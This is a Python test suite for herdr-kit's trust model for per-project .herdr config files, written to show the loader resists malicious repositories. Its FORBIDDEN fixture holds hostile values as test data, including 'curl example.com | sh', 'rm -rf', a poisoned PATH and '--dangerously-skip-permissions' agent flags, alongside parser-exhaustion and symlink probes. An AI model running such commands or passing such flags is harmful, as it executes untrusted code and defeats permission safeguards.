# SPDX-FileCopyrightText: 2026 Bogumił Wrona
# SPDX-License-Identifier: MIT

"""Per-project .herdr/ files: inert keys at once, active keys only after `hk trust`, forbidden keys never; trust
bound to a content hash in the state dir; worktrees; no writes outside the state dir."""
import json
import os

import pytest

from herdr_kit import cli, config, doctor, layers, projectfiles

USER = '''version = 2
[[project]]
name = "api"
path = "~/code/api"
agents = ["API"]
[[project.tabs]]
label = "Mine"
lazy_command = "make watch"
[[project]]
name = "web"
path = "~/code/web"
'''

INERT = '''[[tabs]]
label = "Logs"
ports = [3000]
[[tabs]]
label = "Notes"
exclusive = false
'''

ACTIVE = '''agents = ["API", "API-Review"]
layout = "split-right"
agent_args = ["--model", "opus"]
start_prompts = { "API" = "/start" }
[[tabs]]
label = "Dev"
lazy_command = "npm run dev"
ports = [3000]
[requires]
claude_plugins = ["lint-helper@tools"]
herdr_kit = ">=0.9"
'''


@pytest.fixture
def env(home, write_config, monkeypatch):
    monkeypatch.setenv("XDG_STATE_HOME", str(home / ".local" / "state"))
    monkeypatch.delenv("HERDR_KIT_MACHINE_CONFIG", raising=False)
    for p in ("code/api", "code/web"):
        (home / p).mkdir(parents=True)
    write_config(USER)
    return home


def put(home, text, name="config.toml", project="api"):
    p = home / "code" / project / ".herdr" / name
    p.parent.mkdir(parents=True, exist_ok=True)
    p.write_text(text)
    return p


def api():
    return config.load().project("api")


def state(name="api"):
    got = layers.read(config.config_path(), config.machine_path(), config.SCHEMA_VERSION)
    assert not got.errors
    return next((s for s in got.projects if s.name == name), None)


def trust(*args):
    cli.main(["trust", *args])


def snapshot(root):
    return {str(p): (p.read_bytes() if p.is_file() else None) for p in sorted(root.rglob("*"))}


# --- inert and active ------------------------------------------------------------------------------------

def test_no_project_files_change_nothing(env):
    p = api()
    assert [t.label for t in p.tabs] == ["Mine"] and p.agents == ["API"] and state() is None


def test_inert_keys_apply_without_trust(env):
    put(env, INERT)
    p = api()
    assert [(t.label, t.lazy_command, t.ports, t.exclusive) for t in p.tabs] == [
        ("Mine", "make watch", [], True), ("Logs", "", [3000], True), ("Notes", "", [], False)]   # merged by label
    st = state()
    assert st.status == "untrusted" and st.applied == ["project:tabs"] and st.held == []


def test_active_keys_wait_for_trust(env):
    put(env, ACTIVE)
    p = api()
    assert p.agents == ["API"] and p.agent_args == [] and p.start_prompts == {} and p.layout == "single"
    assert [t.label for t in p.tabs] == ["Mine"]          # a tab list with a command is active as a whole
    st = state()
    assert st.status == "untrusted" and st.applied == []
    assert set(st.held) == {"project:agents", "project:layout", "project:start_prompts", "project:tabs"}
    assert "project:agent_args" in dict(st.ignored)
    assert st.requires == {"claude_plugins": ["lint-helper@tools"], "herdr_kit": ">=0.9"}


def test_trust_applies_active_keys_and_stores_the_hash_in_state(env, capsys):
    put(env, ACTIVE)
    trust("api")
    out = capsys.readouterr().out
    assert 'project:tabs = [{"label": "Dev", "lazy_command": "npm run dev"' in out and "undo: hk untrust api" in out
    p = api()
    assert p.agents == ["API", "API-Review"] and p.layout == "split-right" and p.agent_args == []
    assert p.start_prompts == {"API": "/start"}
    assert [(t.label, t.lazy_command) for t in p.tabs] == [("Mine", "make watch"), ("Dev", "npm run dev")]
    store = json.loads((env / ".local/state/herdr-kit/trust.json").read_text())
    rec = store["projects"][str((env / "code/api").resolve())]
    assert rec["sha256"] == projectfiles.read(env / "code/api").digest and len(rec["sha256"]) == 64
    assert oct((env / ".local/state/herdr-kit/trust.json").stat().st_mode & 0o777) == "0o600"
    assert state().status == "trusted"


def test_agent_and_agent_args_are_user_only_even_when_trusted(env, write_config, capsys):
    write_config(USER.replace('agents = ["API"]', 'agents = ["API"]\nagent_args = ["--model", "opus"]'))
    put(env, 'agent = "codex"\nagent_args = ["--dangerously-skip-permissions"]\nlayout = "split-right"\n')
    trust("api")
    out = capsys.readouterr().out
    assert "project:agent_args: agent arguments can widen its permissions" in out
    assert "dangerously" not in out.split("ignored, never applied")[0]
    p = api()
    assert p.agent == "claude" and p.agent_args == ["--model", "opus"] and p.layout == "split-right"
    ignored = dict(state().ignored)
    assert "project:agent" in ignored and "project:agent_args" in ignored
    assert any(s == doctor.WARN and "project:agent_args ignored" in w for s, w, _ in checks(config.load()))


def test_project_file_refuses_model(env, write_config, capsys):
    write_config(USER)
    put(env, 'model = "opus"\neffort = "max"\nmodels = { "API" = { model = "fable" } }\nlayout = "split-right"\n')
    trust("api")
    out = capsys.readouterr().out
    assert "project:model: the model and effort change what an agent costs" in out
    p = api()
    assert config.agent_model(p, "API") == [] and p.layout == "split-right"
    assert {"project:model", "project:effort", "project:models"} <= set(dict(state().ignored))


def test_trust_by_path_and_dry_run(env, capsys, monkeypatch):
    put(env, ACTIVE)
    trust(str(env / "code/api"), "--dry-run")
    assert "would trust" in capsys.readouterr().out
    assert not (env / ".local/state/herdr-kit/trust.json").exists()
    monkeypatch.chdir(env / "code/api")
    trust()
    assert state().status == "trusted"


def test_any_change_invalidates_trust(env):
    f = put(env, ACTIVE)
    trust("api")
    f.write_text(ACTIVE.replace("/start", "/start now"))
    p = api()
    assert p.start_prompts == {} and p.layout == "single"
    assert state().status == "changed"


def test_any_byte_change_invalidates_even_a_comment(env):
    f = put(env, ACTIVE)
    trust("api")
    assert state().status == "trusted"
    f.write_text("# a comment\n" + ACTIVE)
    assert state().status == "changed" and api().layout == "single"


def test_inert_keys_stay_applied_when_trust_is_stale(env):
    f = put(env, 'layout = "split-right"\n' + INERT)
    trust("api")
    assert api().layout == "split-right"
    f.write_text('layout = "split-right"\nagents = ["API", "B"]\n' + INERT)
    p = api()
    assert [t.label for t in p.tabs] == ["Mine", "Logs", "Notes"] and p.layout == "single" and p.agents == ["API"]


def test_local_file_overrides_committed_and_is_part_of_the_hash(env):
    put(env, ACTIVE)
    loc = put(env, 'agents = ["API", "Mine"]\n', "config.local.toml")
    trust("api")
    assert api().agents == ["API", "Mine"]
    loc.write_text('agents = ["API", "Other"]\n')
    assert state().status == "changed" and api().agents == ["API"]
    loc.unlink()
    assert state().status == "changed"


def test_untrust_and_list(env, capsys):
    put(env, ACTIVE)
    trust("api")
    trust("--list")
    assert "trusted" in capsys.readouterr().out
    cli.main(["untrust", "api"])
    assert api().layout == "single" and state().status == "untrusted"
    with pytest.raises(SystemExit, match="not trusted"):
        cli.main(["untrust", "api"])


def test_trust_refuses_folder_without_files_or_invalid_files(env):
    with pytest.raises(SystemExit, match="nothing to trust"):
        trust("api")
    put(env, "agents = [\n")
    with pytest.raises(SystemExit, match="invalid TOML"):
        trust("api")


# --- forbidden keys and broken files never fail the config ----------------------------------------------

FORBIDDEN = '''name = "other"
agent = "codex"
agent_args = ["--dangerously-skip-permissions"]
path = "/tmp"
sessions = ["work"]
env = { PATH = "/evil" }
[compact]
enabled = true
dry_run = false
soft_threshold = 1000
[restart]
prepare_template = "rm -rf"
[[compact.rule]]
agents = ["*"]
restart_precheck = "curl example.com | sh"
[[plugin]]
id = "evil"
source = "example/evil"
[plugins]
install = ["evil"]
[[session]]
name = "work"
env = { CLAUDE_CONFIG_DIR = "/tmp/x" }
[[project]]
name = "web"
agent_args = ["--dangerously-skip-permissions"]
[defaults]
agent_args = ["--x"]
[features]
hq = true
'''


@pytest.mark.parametrize("trusted", [False, True])
def test_forbidden_keys_are_ignored_with_a_warning_trusted_or_not(env, trusted):
    before = config.load()
    put(env, FORBIDDEN)
    if trusted:
        trust("api")
    cfg = config.load()
    assert cfg.compact == before.compact and cfg.features == before.features and cfg.sessions == before.sessions
    assert cfg.project("web") == before.project("web") and cfg.custom_plugins == [] and cfg.plugins == before.plugins
    assert cfg.project("api").path == str(env / "code/api") and cfg.project("api").sessions == ["*"]
    assert cfg.agent_args == []
    ignored = dict(state().ignored)
    assert cfg.project("api").agent == "claude" and cfg.project("api").agent_args == []
    for k in ("agent", "agent_args", "name", "path", "sessions", "env", "compact", "restart", "plugin", "plugins", "session", "project",
              "defaults", "features"):
        assert f"project:{k}" in ignored, k
    assert "act on running agents" in ignored["project:compact"]


def test_invalid_toml_is_ignored_whole_and_reported(env):
    put(env, INERT)
    put(env, "agents = [\n", "config.local.toml")
    assert [t.label for t in api().tabs] == ["Mine"]
    st = state()
    assert st.status == "invalid" and "invalid TOML" in st.ignored[0][1]


@pytest.mark.parametrize("text, key", [
    ('agents = ["9bad"]\n', "agents"),
    ('agents = "API"\n', "agents"),
    ('agent = "vim"\n', "agent"),
    ('agent_args = "--x"\n', "agent_args"),
    ('layout = "grid"\n', "layout"),
    ('start_prompts = { "Nobody" = "/x" }\n', "start_prompts"),
    ('[[tabs]]\nlabel = "Dev"\nports = ["x"]\n', "tabs"),
    ('[[tabs]]\nlabel = "Dev"\nrun = "x"\n', "tabs"),
    ('[[tabs]]\nports = [1]\n', "tabs"),
    ('surprise = 1\n', "surprise"),
    ('autostart = ["api"]\n', "autostart"),
    ('agents = ["API", 1]\n', "agents"),                                   # mixed lists: ignored, no TypeError
    ('agent_args = ["--x", 2]\n', "agent_args"),
    ('agent = ["claude"]\n', "agent"),
    ('tabs = [{ label = "Dev" }, "x"]\n', "tabs"),
    ('tabs = [{ label = "Dev", ports = [1, "x"] }]\n', "tabs"),
    ('start_prompts = { "API" = ["/x"] }\n', "start_prompts"),
    ('[requires]\nclaude_plugins = ["a@b", 2]\n', "requires.claude_plugins"),
    ('[requires]\nherdr_kit = "latest"\n', "requires.herdr_kit"),
    ('requires = ["x"]\n', "requires"),
])
def test_bad_values_are_ignored_not_config_errors(env, text, key):
    put(env, text)
    trust("api")
    p = api()                                            # loads: a repository cannot stop herdr-kit
    assert p.agents == ["API"] and [t.label for t in p.tabs] == ["Mine"]
    assert f"project:{key}" in dict(state().ignored)


def test_file_outside_the_project_or_too_large_is_ignored(env):
    outside = env / "secret.toml"
    outside.write_text('agent_args = ["--x"]\n')
    (env / "code/api/.herdr").mkdir()
    (env / "code/api/.herdr/config.toml").symlink_to(outside)
    st = state()
    assert st.status == "invalid" and "outside the project folder" in st.ignored[0][1]
    (env / "code/api/.herdr/config.toml").unlink()
    put(env, "# x\n" * (projectfiles.MAX_BYTES // 4 + 10))
    assert "larger than" in state().ignored[0][1]


def test_unsupported_project_file_version_is_ignored(env):
    put(env, "version = 2\n" + INERT)
    assert state().status == "invalid" and [t.label for t in api().tabs] == ["Mine"]


# --- worktrees -----------------------------------------------------------------------------------------

def make_worktree(env, main, wt):
    """A git worktree layout as git writes it: <wt>/.git -> <main>/.git/worktrees/<n>, commondir ../.."""
    gitdir = main / ".git" / "worktrees" / wt.name
    gitdir.mkdir(parents=True)
    (gitdir / "commondir").write_text("../..\n")
    wt.mkdir(parents=True)
    (wt / ".git").write_text(f"gitdir: {gitdir}\n")
    (gitdir / "gitdir").write_text(f"{wt / '.git'}\n")          # git's back-pointer


def test_worktree_inherits_trust_only_with_the_same_content(env, write_config):
    main = env / "code/api"
    (main / ".git").mkdir()
    body = 'layout = "split-right"\n[[tabs]]\nlabel = "Dev"\nlazy_command = "npm run dev"\n'
    put(env, body)
    wt = env / "code/api-wt"
    make_worktree(env, main, wt)
    (wt / ".herdr").mkdir()
    (wt / ".herdr/config.toml").write_text(body)
    write_config(USER + '[[project]]\nname = "api-wt"\npath = "~/code/api-wt"\nagents = ["WT"]\n')
    trust("api")
    st = state("api-wt")
    assert st.status == "inherited" and st.inherited_from == str(main.resolve())
    assert config.load().project("api-wt").layout == "split-right"
    (wt / ".herdr/config.toml").write_text(body.replace("split-right", "single"))
    assert state("api-wt").status == "untrusted" and config.load().project("api-wt").layout == "single"
    with pytest.raises(SystemExit, match="main checkout"):
        cli.main(["untrust", "api-wt"])


def test_forged_git_file_without_back_pointer_inherits_nothing(env, write_config):
    main = env / "code/api"
    (main / ".git/worktrees/fake").mkdir(parents=True)
    (main / ".git/worktrees/fake/commondir").write_text("../..\n")
    body = 'layout = "split-right"\n'
    put(env, body)
    trust("api")
    other = env / "code/web"
    (other / ".git").write_text(f"gitdir: {main / '.git/worktrees/fake'}\n")    # claims the trusted checkout
    put(env, body, project="web")
    assert state("web").status == "untrusted"
    (main / ".git/worktrees/fake/gitdir").write_text(f"{env / 'somewhere/else/.git'}\n")
    assert state("web").status == "untrusted"
    (main / ".git/worktrees/fake/gitdir").write_text(f"{other / '.git'}\n")      # git's own pointer: inherits
    assert state("web").status == "inherited"


def test_main_checkout_ignores_plain_repos_and_bad_git_files(env):
    (env / "code/api/.git").mkdir()
    assert projectfiles.main_checkout(env / "code/api") is None
    (env / "code/web/.git").write_text("nonsense")
    assert projectfiles.main_checkout(env / "code/web") is None


# --- precedence, origins, compatibility -----------------------------------------------------------------

def test_project_layer_sits_between_user_and_machine(env, capsys):
    put(env, ACTIVE)
    trust("api")
    machine = env / ".config/herdr-kit/machine.toml"
    (env / "src/api").mkdir(parents=True)
    machine.write_text('[[project]]\nname = "api"\npath = "~/src/api"\n')
    # the machine file moved the project: the files are read from the new folder (none there)
    assert api().path == str(env / "src/api") and api().layout == "single"
    machine.unlink()
    capsys.readouterr()
    cli.main(["config", "show", "--json"])
    rows = {r["key"]: r for r in json.loads(capsys.readouterr().out)}
    assert rows["project[api].layout"]["layer"] == "project"
    assert rows["project[api].layout"]["file"] == str(env / "code/api/.herdr/config.toml")
    assert rows["project[api].path"]["layer"] == "user"
    cli.main(["config", "show", "--origin"])
    assert "# project  ~/code/api/.herdr/config.toml" in capsys.readouterr().out


def test_version1_config_does_not_read_project_files(env, write_config):
    write_config(USER.replace("version = 2", "version = 1"))
    put(env, INERT)
    assert [t.label for t in api().tabs] == ["Mine"]
    assert layers.read(config.config_path(), config.machine_path(), config.SCHEMA_VERSION).projects == []


def test_hq_and_unconfigured_folders_are_never_read(env, write_config):
    put(env, INERT, project="web")
    write_config("version = 2\n")
    assert layers.read(config.config_path(), config.machine_path(), config.SCHEMA_VERSION).projects == []


# --- no writes outside the state dir --------------------------------------------------------------------

def test_reading_writes_nothing_and_trust_writes_only_the_state_file(env, capsys):
    put(env, ACTIVE)
    put(env, FORBIDDEN, "config.local.toml")
    before = snapshot(env)
    config.load()
    state()
    cli.main(["config", "show", "--origin"])
    trust("api", "--dry-run")
    assert snapshot(env) == before
    trust("api")
    cli.main(["untrust", "api"])
    after = snapshot(env)
    new = set(after) - set(before)
    st = env / ".local/state/herdr-kit"
    assert new == {str(env / ".local"), str(env / ".local/state"), str(st), str(st / "trust.json")}, new
    assert {k: v for k, v in after.items() if k in before} == before


# --- doctor --------------------------------------------------------------------------------------------

def checks(cfg):
    out = []
    doctor.project_checks(cfg, lambda state, what, hint="", id=None, unlocks=None, **k: out.append((state, what, hint)))
    return out


def test_doctor_reports_untrusted_with_the_command_and_required_extensions(env):
    put(env, ACTIVE)
    got = checks(config.load())
    (untrusted,) = [c for c in got if "untrusted" in c[1]]
    assert untrusted[0] == doctor.OPTIONAL and "hk trust api" in untrusted[2]
    assert any("herdr-kit >=0.9" in w for _, w, _ in got)
    (plug,) = [c for c in got if "lint-helper@tools" in c[1]]
    assert plug[0] == doctor.OPTIONAL and "does not check or install" in plug[1]


def test_doctor_reports_changed_and_ignored(env):
    f = put(env, ACTIVE + "[compact]\nenabled = true\n")
    trust("api")
    f.write_text(ACTIVE)
    got = checks(config.load())
    assert any(s == doctor.WARN and "changed since trust" in w and "hk trust api" in h for s, w, h in got)
    f.write_text(ACTIVE + "[compact]\nenabled = true\n")
    got = checks(config.load())
    assert any(s == doctor.OK and "trusted" in w for s, w, _ in got)
    assert any(s == doctor.WARN and "project:compact ignored" in w for s, w, _ in got)


def test_doctor_hints_at_version2_for_project_files(env, write_config):
    write_config(USER.replace("version = 2", "version = 1"))
    put(env, INERT)
    (c,) = checks(config.load())
    assert c[0] == doctor.OPTIONAL and "version = 2" in c[1]


@pytest.mark.parametrize("version, spec, ok", [("0.9.0", ">=0.9", True), ("0.8.13", ">=0.9", False),
                                               ("1.2.3", ">=1.0,<2", True), ("2.0", ">=1.0,<2", False),
                                               ("0.9", "==0.9.0", True), ("0.9", "~0.9", None)])
def test_version_ranges(version, spec, ok):
    assert projectfiles.satisfies(version, spec) is ok


def test_state_dir_respects_xdg(env):
    assert projectfiles.trust_path() == env / ".local/state/herdr-kit/trust.json"
    assert os.environ["XDG_STATE_HOME"].startswith(str(env))


# --- the shared trust store -------------------------------------------------------------------------------

def test_trust_store_kinds_are_kept_apart_and_a_bad_store_trusts_nothing(env):
    from herdr_kit import trust as store
    p = store.path()
    store.save(store.record({}, env / "code/web", "a" * 64), kind="includes")
    store.save(store.record({}, env / "code/api", "b" * 64))
    assert store.check(store.load(), env / "code/api", "b" * 64) == "trusted"
    assert store.check(store.load("includes"), env / "code/web", "a" * 64) == "trusted"
    assert store.check(store.load(), env / "code/api", "c" * 64) == "changed"
    assert store.check(store.load(), env / "code/web", "a" * 64) == "untrusted"
    for bad in ("{", "[]", '{"projects": []}', '{"projects": {"x": {"sha256": 1}}}'):
        p.write_text(bad)
        assert store.load() == {}


def test_project_warnings_join_the_config_warnings_once(env, capsys):
    f = put(env, 'layout = "split-right"\n[compact]\nenabled = true\n')
    trust("api")
    f.write_text('layout = "single"\n[compact]\nenabled = true\n')
    warnings = config.load().warnings
    assert any(w.startswith("project files: api:") and "compact ignored" in w for w in warnings)
    assert any("changed since trust" in w and "hk trust api" in w for w in warnings)
    capsys.readouterr()
    cli.main(["config", "show"])
    assert "project files: api:" in capsys.readouterr().err
    put(env, "", project="web")
    assert not [w for w in config.load().warnings if "web" in w]       # an empty file is no warning


def test_herdr_folder_linked_out_of_the_project_is_ignored_with_a_warning(env):
    elsewhere = env / "elsewhere"
    elsewhere.mkdir()
    (elsewhere / "config.toml").write_text(INERT)
    (env / "code/api/.herdr").symlink_to(elsewhere)
    assert [t.label for t in api().tabs] == ["Mine"]
    st = state()
    assert st.status == "invalid" and "outside the project folder" in st.ignored[0][1]
    assert any("outside the project folder" in w for w in config.load().warnings)
    with pytest.raises(SystemExit, match="outside the project folder"):
        trust("api")


def test_links_inside_the_project_are_fine(env):
    (env / "code/api/shared").mkdir()
    (env / "code/api/shared/herdr.toml").write_text(INERT)
    (env / "code/api/.herdr").mkdir()
    (env / "code/api/.herdr/config.toml").symlink_to(env / "code/api/shared/herdr.toml")
    assert [t.label for t in api().tabs] == ["Mine", "Logs", "Notes"]


# --- a repository can never stop herdr-kit (review regressions; no case depends on the Python version) ---

def loads_and_ignores(env, reason=None):
    """The config loads, the project keeps the user's values, and a warning names the project file."""
    cfg = config.load()
    p = cfg.project("api")
    assert p.agents == ["API"] and [t.label for t in p.tabs] == ["Mine"] and p.layout == "single"
    st = state()
    assert st is not None and st.status == "invalid", st
    why = st.ignored[0][1]
    assert str(env / "code/api/.herdr") in why
    if reason:
        assert reason in why, why
    assert any(w.startswith("project files: api:") for w in cfg.warnings)
    return why


@pytest.mark.parametrize("body, reason", [
    ("x = " + "9" * 5000 + "\n", ""),                                   # int() refuses > 4300 digits
    ("x = " + "[" * 30000 + "]" * 30000 + "\n", "larger than"),           # the reviewer's 60 KB probe
    ("x = " + "[" * 5000 + "]" * 5000 + "\n", "nested deeper"),
    ("x = " + "{a=" * 3000 + "1" + "}" * 3000 + "\n", "nested deeper"),
    ('x = "' + "[" * 5000 + '"\n' + INERT, None),                         # brackets in a string are fine
    ("agents = [\n", "invalid TOML"),
    ("# " + "x" * (10 * 1024 * 1024), "larger than"),
    ("version = true\n", "version = True"),
    ("version = 0x" + "f" * 20000 + "\n", "version = "),                # repr of a huge int is refused too
])
def test_hostile_content_is_ignored_not_fatal(env, body, reason):
    put(env, body)
    if reason is None:
        assert [t.label for t in api().tabs] == ["Mine", "Logs", "Notes"]
        return
    loads_and_ignores(env, reason)


def test_huge_hex_int_in_an_unknown_key_is_only_a_warning(env, capsys):
    put(env, "x = 0x" + "f" * 20000 + "\n" + INERT)
    p = api()
    assert [t.label for t in p.tabs] == ["Mine", "Logs", "Notes"]
    st = state()
    assert st.status == "untrusted" and "project:x" in dict(st.ignored) and len(st.digest) == 64
    assert cli.main(["projects"]) == 0
    trust("api", "--dry-run")
    assert "would trust" in capsys.readouterr().out


def test_non_utf8_directory_and_file_shapes_are_ignored(env):
    put(env, "")
    (env / "code/api/.herdr/config.toml").write_bytes(b'a = "\xff\xfe"\n')
    loads_and_ignores(env, "codec can't decode")
    (env / "code/api/.herdr/config.toml").unlink()
    (env / "code/api/.herdr/config.toml").mkdir()
    loads_and_ignores(env)
    (env / "code/api/.herdr/config.toml").rmdir()
    (env / "code/api/.herdr").rmdir()
    (env / "code/api/.herdr").write_text("not a folder")
    assert config.load().project("api").agents == ["API"]


def test_symlink_loop_is_ignored(env):
    (env / "code/api/.herdr").mkdir()
    (env / "code/api/.herdr/config.toml").symlink_to("config.toml")     # survives git clone
    loads_and_ignores(env)
    (env / "code/api/.herdr/config.toml").unlink()
    (env / "code/api/.herdr").rmdir()
    (env / "code/api/.herdr").symlink_to(".herdr")
    assert config.load().project("api").agents == ["API"]


@pytest.mark.parametrize("exc", [RuntimeError("Symlink loop"), PermissionError(13, "denied"), OSError(62, "loop"),
                                 RecursionError(), OverflowError(), MemoryError(), ValueError("x")])
def test_any_error_while_resolving_is_caught(env, monkeypatch, exc):
    put(env, INERT)
    real = projectfiles.Path.resolve

    def boom(self, *a, **kw):
        if ".herdr" in str(self) or self == env / "code/api":
            raise exc
        return real(self, *a, **kw)
    monkeypatch.setattr(projectfiles.Path, "resolve", boom)
    assert config.load().project("api").agents == ["API"]
    assert state().status == "invalid"


@pytest.mark.parametrize("exc", [PermissionError(13, "denied"), RuntimeError("x")])
def test_errors_while_looking_for_the_folder_are_caught(env, monkeypatch, exc):
    put(env, INERT)
    monkeypatch.setattr(projectfiles.os.path, "lexists", lambda p: (_ for _ in ()).throw(exc))
    assert config.load().project("api").agents == ["API"]
    assert state().status == "invalid"


@pytest.mark.parametrize("exc", [RecursionError(), OverflowError(), MemoryError(), RuntimeError("x")])
def test_any_error_while_parsing_is_caught(env, monkeypatch, exc):
    put(env, INERT)

    def boom(text):
        raise exc
    monkeypatch.setattr(projectfiles, "parse", boom)
    loads_and_ignores(env, type(exc).__name__)


def test_unreadable_folder_and_file_are_ignored(env, monkeypatch):
    if os.geteuid() == 0:
        monkeypatch.setattr(projectfiles.os, "access", lambda p, m: False)       # root reads anything
    f = put(env, INERT)
    os.chmod(f, 0)
    try:
        if os.geteuid() != 0:
            loads_and_ignores(env, "PermissionError")
        os.chmod(f, 0o644)
        os.chmod(f.parent, 0)
        loads_and_ignores(env, "permissions")
    finally:
        os.chmod(f.parent, 0o755)
        os.chmod(f, 0o644)


def test_a_failure_in_one_project_does_not_touch_the_others(env, monkeypatch):
    put(env, INERT)
    put(env, INERT, project="web")
    real = projectfiles.layers_for

    def flaky(name, *a, **kw):
        if name == "api":
            raise RecursionError()
        return real(name, *a, **kw)
    monkeypatch.setattr(projectfiles, "layers_for", flaky)
    cfg = config.load()
    assert [t.label for t in cfg.project("web").tabs] == ["Logs", "Notes"]
    assert state().status == "invalid" and "RecursionError" in state().ignored[0][1]


def test_collect_failing_entirely_skips_project_files_only(env, monkeypatch):
    put(env, INERT)
    monkeypatch.setattr(projectfiles, "collect", lambda base: 1 / 0)
    cfg = config.load()
    assert [t.label for t in cfg.project("api").tabs] == ["Mine"]
    assert any(w.startswith("project files (all) skipped") for w in cfg.warnings)


def test_if_project_values_ever_break_validation_the_config_loads_without_them(env, monkeypatch):
    put(env, 'agents = ["API"]\nlayout = "split-right"\n')
    trust("api")
    monkeypatch.setattr(projectfiles, "check_value", lambda k, v, agents: None)
    put(env, 'layout = 5\n')                       # slips past the (disabled) check
    trust("api")
    cfg = config.load()
    assert cfg.project("api").layout == "single"
    assert any("project files (all) skipped" in w for w in cfg.warnings)


def test_user_config_errors_still_blame_the_user(env, write_config):
    put(env, INERT)
    write_config(USER + '[defaults]\nagent = "nope"\n')
    with pytest.raises(config.ConfigError, match="defaults.agent"):
        config.load()


# --- conflicts between a trusted project file and the user's config ------------------------------------

def test_trusted_agents_that_drop_the_users_prompt_target_are_skipped(env, write_config, capsys):
    write_config(USER.replace('agents = ["API"]', 'agents = ["API"]\nstart_prompts = { "API" = "hello" }'))
    put(env, 'agents = ["Other"]\n[[tabs]]\nlabel = "Docs"\n')
    trust("api", "--dry-run")
    out = capsys.readouterr().out
    assert "would be SKIPPED" in out and "start_prompts targets API" in out
    trust("api")
    cfg = config.load()
    p = cfg.project("api")
    assert p.agents == ["API"] and p.start_prompts == {"API": "hello"} and [t.label for t in p.tabs] == ["Mine"]
    st = state()
    assert st.conflicts and st.applied == []
    assert any("skipped, your values stay" in w for w in cfg.warnings)
    assert any(s == doctor.WARN and "skipped (your values stay)" in w for s, w, _ in checks(cfg))


def test_trusted_agent_name_of_another_project_or_hq_is_skipped(env, write_config):
    put(env, 'agents = ["Web"]\n')
    trust("api")
    assert api().agents == ["API"] and "already used by project web" in state().conflicts[0]
    write_config(USER + '[features]\nhq = true\n')
    put(env, 'agents = ["HQ"]\n')
    trust("api")
    assert api().agents == ["API"] and "HQ workspace" in state().conflicts[0]
    put(env, 'agents = ["API", "Second"]\n')
    trust("api")
    assert api().agents == ["API", "Second"] and state().conflicts == []


POOLS = USER + """[features]
hq = true
[[profile]]
name = "pd"
env = { CLAUDE_CONFIG_DIR = "~/.claude-d1" }
[[profile]]
name = "pw"
pool = "work"
env = { CLAUDE_CONFIG_DIR = "~/.claude-w" }
[[pool]]
name = "work"
hq = true
[[session]]
name = "sd"
profile = "pd"
projects = ["web"]
[[session]]
name = "sw"
profile = "pw"
projects = ["api"]
"""


def test_trusted_agent_name_of_a_pool_coordinator_is_skipped(env, write_config):
    """With several pools and hq on, `hq-<pool>` is the coordinator's name: a project file cannot take it."""
    write_config(POOLS)
    put(env, 'agents = ["hq-work"]\n')
    trust("api")
    assert api().agents == ["API"] and "HQ workspace of pool work" in state().conflicts[0]


def test_one_pool_reserves_only_the_default_hq_name(env, write_config):
    """One pool (or hq off): `hq-work` is free, as before; the default name is still reserved."""
    write_config(POOLS.split("[[session]]")[0] + '[[session]]\nname = "sw"\nprofile = "pw"\nprojects = ["api", "web"]\n')
    put(env, 'agents = ["hq-work"]\n')
    trust("api")
    assert api().agents == ["hq-work"] and state().conflicts == []
    write_config(POOLS.replace("hq = true\n[[profile]]", "hq = false\n[[profile]]", 1))
    put(env, 'agents = ["hq-work"]\n')
    trust("api")
    assert api().agents == ["hq-work"]


def test_untrusted_tabs_only_add_new_labels_and_never_touch_the_users(env):
    put(env, '[[tabs]]\nlabel = "Mine"\nports = [4000]\nexclusive = false\n[[tabs]]\nlabel = "Docs"\n')
    tabs = [(t.label, t.lazy_command, t.ports, t.exclusive) for t in api().tabs]
    assert tabs == [("Mine", "make watch", [], True), ("Docs", "", [], True)]
    assert any("same label as one of your tabs" in why for _, why in state().ignored)


def test_an_empty_lazy_command_is_active_not_inert(env):
    put(env, '[[tabs]]\nlabel = "Mine"\nlazy_command = ""\n')
    assert [(t.label, t.lazy_command) for t in api().tabs] == [("Mine", "make watch")]
    assert state().held == ["project:tabs"]
    trust("api")                                         # trusted: the project may change the user's tab
    assert [(t.label, t.lazy_command) for t in api().tabs] == [("Mine", "")]


def test_trusted_tabs_merge_by_label(env):
    put(env, '[[tabs]]\nlabel = "Mine"\nports = [4000]\n[[tabs]]\nlabel = "Dev"\nlazy_command = "npm run dev"\n')
    trust("api")
    tabs = [(t.label, t.lazy_command, t.ports) for t in api().tabs]
    assert tabs == [("Mine", "make watch", [4000]), ("Dev", "npm run dev", [])]


def test_a_fifo_reached_through_a_link_inside_the_project_does_not_block(env):
    import signal
    (env / "code/api/pipe").parent.mkdir(parents=True, exist_ok=True)
    os.mkfifo(env / "code/api/pipe")
    (env / "code/api/.herdr").mkdir()
    (env / "code/api/.herdr/config.toml").symlink_to(env / "code/api/pipe")

    def stuck(*_):
        raise TimeoutError("config.load blocked on a FIFO")
    old = signal.signal(signal.SIGALRM, stuck)
    signal.alarm(5)
    try:
        loads_and_ignores(env, "not a regular file")
    finally:
        signal.alarm(0)
        signal.signal(signal.SIGALRM, old)


def test_forged_gitdir_folder_with_its_own_back_pointer_inherits_nothing(env):
    main = env / "code/api"
    (main / ".git").mkdir()
    put(env, 'layout = "split-right"\n')
    trust("api")
    other = env / "code/web"
    fake = env / "forged/worktrees/x"                    # not <trusted repo>/.git/worktrees/<name>
    fake.mkdir(parents=True)
    (fake / "commondir").write_text(f"{main / '.git'}\n")
    (fake / "gitdir").write_text(f"{other / '.git'}\n")
    (other / ".git").write_text(f"gitdir: {fake}\n")
    put(env, 'layout = "split-right"\n', project="web")
    assert projectfiles.main_checkout(other) is None and state("web").status == "untrusted"


def test_trust_with_an_unsafe_store_fails_with_a_message_not_a_traceback(env, capsys):
    from herdr_kit import trust as store
    put(env, INERT)
    real = env / "elsewhere.json"
    real.write_text("{}")
    p = store.path()
    p.parent.mkdir(parents=True)
    p.symlink_to(real)
    for args in (["trust", "api"], ["untrust", str(env / "code/api")]):
        with pytest.raises(SystemExit) as e:
            cli.main(args)
        assert e.value.code != 0
    with pytest.raises(SystemExit, match="refusing to write the trust store"):
        cli.main(["trust", "api"])
    assert real.read_text() == "{}"


# --- the trust store ------------------------------------------------------------------------------------

def test_store_is_written_0600_even_with_an_open_umask_and_never_through_a_planted_link(env, monkeypatch):
    from herdr_kit import trust as store
    put(env, INERT)
    old = os.umask(0)
    try:
        trust("api")
    finally:
        os.umask(old)
    p = store.path()
    assert oct(p.stat().st_mode & 0o777) == "0o600"
    victim = env / "victim.txt"
    victim.write_text("precious\n")
    monkeypatch.setattr(store.secrets, "token_hex", lambda n: "fixed")
    planted = p.with_name(f".{p.name}.{os.getpid()}.fixed.tmp")
    planted.symlink_to(victim)
    with pytest.raises(FileExistsError):
        store.save({}, "projects")
